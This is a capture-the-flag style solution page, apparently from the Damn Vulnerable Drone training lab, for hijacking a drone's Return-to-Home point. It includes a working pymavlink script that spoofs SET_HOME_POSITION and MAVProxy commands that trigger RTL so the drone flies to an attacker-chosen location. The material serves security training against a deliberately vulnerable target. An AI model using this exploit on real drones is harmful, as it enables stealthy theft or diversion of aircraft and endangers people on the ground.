# Return to Home Point Override

**Category:** Injection

**Tagline:** *Override the Return to Home (RTH) point of the drone using pymavlink.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Return-to-Home-Point-Override)

---

## Description

Changing the Return to Home (RTH) point of a drone involves sending the `SET_HOME_POSITION` command to update the coordinates used by the drone when executing Return-to-Launch (RTL) or failsafe behaviors. If an attacker can spoof this command while the drone is armed or flying, it can silently redirect the RTH behavior to an unintended location — for example, **an attacker-controlled landing zone**.

This injection attack targets the drone's internal navigation logic rather than external telemetry, making it a particularly stealthy method to influence mission outcome.

---

## Resources

- [pymavlink](https://pypi.org/project/pymavlink/)
- [MAVLink: SET_HOME_POSITION](https://mavlink.io/en/messages/common.html#SET_HOME_POSITION)

---

## Solution Guide

### Step 1. Install pymavlink

```bash
pip install pymavlink
```

### Step 2. Create the Override Script

Save the following as `set_home_override.py` and replace the target coordinates/IP with your desired values:

```python
from pymavlink import mavutil
import time

def override_home_position(target_ip, target_port, new_lat, new_lon, new_alt):
    """
    Override the drone's Return-to-Home point to a new location.
    The drone will return to this position on RTL or failsafe trigger.
    """
    mav = mavutil.mavlink_connection(f'tcp:{target_ip}:{target_port}')
    mav.wait_heartbeat()
    print(f"Connected: sys={mav.target_system}")

    # Send SET_HOME_POSITION command
    mav.mav.set_home_position_send(
        mav.target_system,
        int(new_lat * 1e7),     # latitude (degE7)
        int(new_lon * 1e7),     # longitude (degE7)
        int(new_alt * 1000),    # altitude (mm MSL)
        0, 0, 0,                # local position x, y, z
        [1, 0, 0, 0],           # quaternion (identity)
        0, 0, 0,                # approach vector
        int(time.time() * 1e6)  # timestamp
    )
    print(f"Home position overridden to: lat={new_lat}, lon={new_lon}, alt={new_alt}m")

if __name__ == '__main__':
    # Attacker-controlled landing zone coordinates
    ATTACKER_LAT = 37.4220  # Example: Attacker location
    ATTACKER_LON = -122.0841
    ATTACKER_ALT = 10.0     # 10 meters MSL

    override_home_position('10.13.0.3', 5760, ATTACKER_LAT, ATTACKER_LON, ATTACKER_ALT)
```

### Step 3. Run the Script

```bash
python3 set_home_override.py
```

### Step 4. Trigger RTL to Confirm

Via MAVProxy or QGC, trigger RTL mode:

```bash
mavproxy.py --master=tcp:10.13.0.3:5760
> mode RTL
```

The drone should fly to the attacker-specified location instead of its original launch point.

### ⚠️ Impact

- Drone is redirected to attacker's location on any failsafe trigger
- Extremely stealthy — no visible change in normal flight
- Works silently while drone continues its mission
